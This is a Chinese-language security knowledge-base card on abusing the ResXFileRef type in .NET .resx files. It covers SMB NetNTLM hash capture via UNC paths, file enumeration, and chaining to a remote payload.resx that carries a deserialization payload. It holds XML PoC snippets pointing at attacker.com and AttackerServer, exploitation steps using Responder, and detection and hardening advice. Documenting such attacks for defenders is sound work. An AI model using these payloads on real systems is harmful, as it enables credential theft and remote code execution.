---
id: web-dotnet-deser-resx-resxfileref-unc-smb-hash-file-enum-remote-resource
title: .resx 的 System.Resources.ResXFileRef 类型转换器：value 引用 UNC 路径加载外部/远程资源，导致 SMB 哈希劫持、错误消息文件枚举，并可链式加载含恶意对象的远程 .resx
type: scenario
domain: web
path: web/dotnet/deserialization
technique: resx-resxfileref-unc-smb-hash-file-enum-remote-resource
tags:
- dotnet
- aspnet
- resx
- resxfileref
- smb
- ntlm
- file-enumeration
- unc
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1357
  verified_at: '2026-12-17T10:51:38+08:00'
  notes: 已对照原文全文核对：ResXFileRef 的 type="System.Resources.ResXFileRef, System.Windows.Forms"、value 的『路径; 程序集类型』格式、支持 String/Byte[]/MemoryStream、UNC 路径导致 SMB 哈希劫持与错误消息文件枚举、以 ResXResourceSet 远程 payload.resx 绕过初始资源限制的两段 PoC 均与原文（含 PublicKeyToken=b77a5c561934e089 等细节）一致；客户端工具作为目标风险更高的描述一致。原文未给受影响版本区间，affected_versions 保持省略；CVE 无；domain=web 与 path 首段一致；无 CTF 名/URL/来源/文章 ID；未在本机复现 PoC。
url: /docs/web/dotnet/deserialization/web-dotnet-deser-resx-resxfileref-unc-smb-hash-file-enum-remote-resource/
draft: false
kb_aliases:
- ResXFileRef
- resx UNC 路径
- resx SMB 哈希劫持
- 资源文件文件枚举
- ResXResourceSet 远程加载
- System.Resources.ResXFileRef
---

## 一句话结论

`.resx` 资源文件的 `<data>` 标签可写 `type="System.Resources.ResXFileRef, System.Windows.Forms"`，其 value 是「外部文件路径; 目标程序集类型」：`ResXResourceReader` 会用 ResXFileRef 的 TypeConverter 打开该路径加载外部文件。把路径写成攻击者的 UNC 共享（`\\attacker\...`）即触发 SMB 认证造成 SMB 哈希劫持，通过错误消息可做文件存在性枚举；把目标类型写成 `System.Resources.ResXResourceSet` 并指向远程 `.resx`，还能借它链式读取含恶意对象的远程资源文件，绕过对初始资源文件的限制。

## 原理

- **ResXFileRef 类型转换**：解析 `.resx` 时，遇到 `type="System.Resources.ResXFileRef, System.Windows.Forms"`（或 `System.Resources.ResXFileRef`）的 data 节点，`ResXResourceReader` 调用 ResXFileRef 的 TypeConverter：按 value 的 `path; AssemblyQualifiedTypeName` 读取外部文件并转换成目标类型（支持 `String`、`Byte[]`、`MemoryStream` 等）。
- **路径可控 → UNC**：value 中的 path 可以是 UNC 路径。目标处理资源时会对 `\\attacker\share\...` 发起 SMB 连接，Windows 下会自动带当前用户/主机的 NTLM 认证，攻击者在自己的 SMB 服务端（Responder 等）即可捕获 NetNTLM 哈希（客户端工具成为目标时这一风险更高；捕获后可离线爆破或中继）。
- **错误消息文件枚举**：ResXFileRef 打开/转换文件失败时返回的错误消息会区分不同原因，可用不同路径探测目标主机上的文件是否存在（原文：「`ResXFileRef` 类型也可以通过错误消息来进行文件枚举」）。
- **链式远程资源绕过**：把目标类型写成 `System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089`，value 指向攻击者托管的 `payload.resx`，读取器会再解析这份远程资源——其中可再夹带 BinaryFormatter/TypeConverter 反序列化 payload；这也被用来「加载包含恶意序列化对象文件，绕过对初始资源文件的潜在限制」（例如初始入口对资源内容有校验/过滤，或只能控制部分字段）。
- **为什么成立**：ResXFileRef 是 .NET 资源格式的合法内建功能，解析器无条件信任 value 中的路径与程序集类型名，不限制为本地受控目录或白名单文件。

## 触发条件

- 攻击者可控制/影响 `.resx` 文件的 data 节点内容（上传、导入、协作平台、模板等）。
- 目标 .NET 环境可解析 ResXFileRef（`System.Windows.Forms` 在 .NET Framework 中默认可用）。
- UNC 场景要求目标能出站访问攻击者 SMB 端口（445）并能被解析器走到网络路径；文件枚举要求能观察到错误消息/差异。
- 链式远程资源场景要求目标可访问攻击者的 HTTP/SMB 托管 .resx。

## 利用步骤

1. 在恶意 `.resx` 中插入 ResXFileRef data 标签：`type="System.Resources.ResXFileRef, System.Windows.Forms"`，value 为 `\\AttackerServer\test\test;System.Byte[], mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089`。
2. 让目标读取/编译该资源文件（上传→触发，见关联卡）。
3. SMB 侧：在攻击机运行 Responder/伪 SMB 监听，观察目标发来的 NTLM 协商，捕获 NetNTLM 哈希；文件枚举：按返回错误信息判断路径是否存在。
4. 远程资源绕过：把 value 改成 `\\attacker.com\payload.resx; System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089`，在攻击者托管的 payload.resx 中放入 BinaryFormatter/TypeConverter 反序列化 payload（见关联卡）。
5. 目标解析远程 .resx 时进入资源反序列化流程 → 命令执行。

## PoC

UNC 加载远程 .resx（链式）：

```xml
<data name="foobar" type="System.Resources.ResXFileRef">
 <value>
 \\attacker.com\payload.resx; System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089
 </value>
</data>
```

UNC 路径用于文件枚举 / SMB 哈希劫持：

```xml
<data name="foobar" type="System.Resources.ResXFileRef, System.Windows.Forms">
 <value>\\AttackerServer\test\test;System.Byte[], mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089</value>
</data>
```

## 变体与关联

- 同一文件格式的反序列化 sink：[[web-dotnet-deser-resx-resource-mimetype-binaryformatter-typeconverter-rce]]（mimetype → BinaryFormatter/SoapFormatter、type → TypeConverter）。
- 服务器侧投递：[[web-dotnet-deser-iis-upload-resx-app-localresources-aspx-trigger-rce]]（上传到 App_LocalResources 后请求 .aspx 触发）。
- 关联：[[web-dotnet-deser-sharepoint-webpart-typeconverter-cve-2020-0932]]（SharePoint WebPart 经 TypeConverter 实例化任意类型，借 ResXFileRef 读取远程 .resources + ResourceSet 触发 BinaryFormatter RCE）。
- 边界：.NET Core 等不含 System.Windows.Forms 的环境无法解析 ResXFileRef；目标禁 SMB 出站时 UNC 不可达；错误消息不返回给攻击者时枚举不可用。

## 检测与防御

- 不信任任何资源文件：解析 `.resx` 时若必须支持 ResXFileRef，应限制路径为本地白名单目录、拒绝 UNC/网络路径，并对程序集类型名做白名单。
- 网络侧：限制服务器访问外部 445/SMB；对出站 SMB 认证做告警（可发现 Responder 类攻击）。
- 检测：.resx 中出现 `System.Resources.ResXFileRef` 且 value 以 `\\` 开头或指向外部主机；进程对陌生主机的 SMB 连接与 NTLM 协商。
- 加固：上传/导入白名单排除 `.resx`/`.resources`；补丁与 MOTW 保护（见关联卡）。
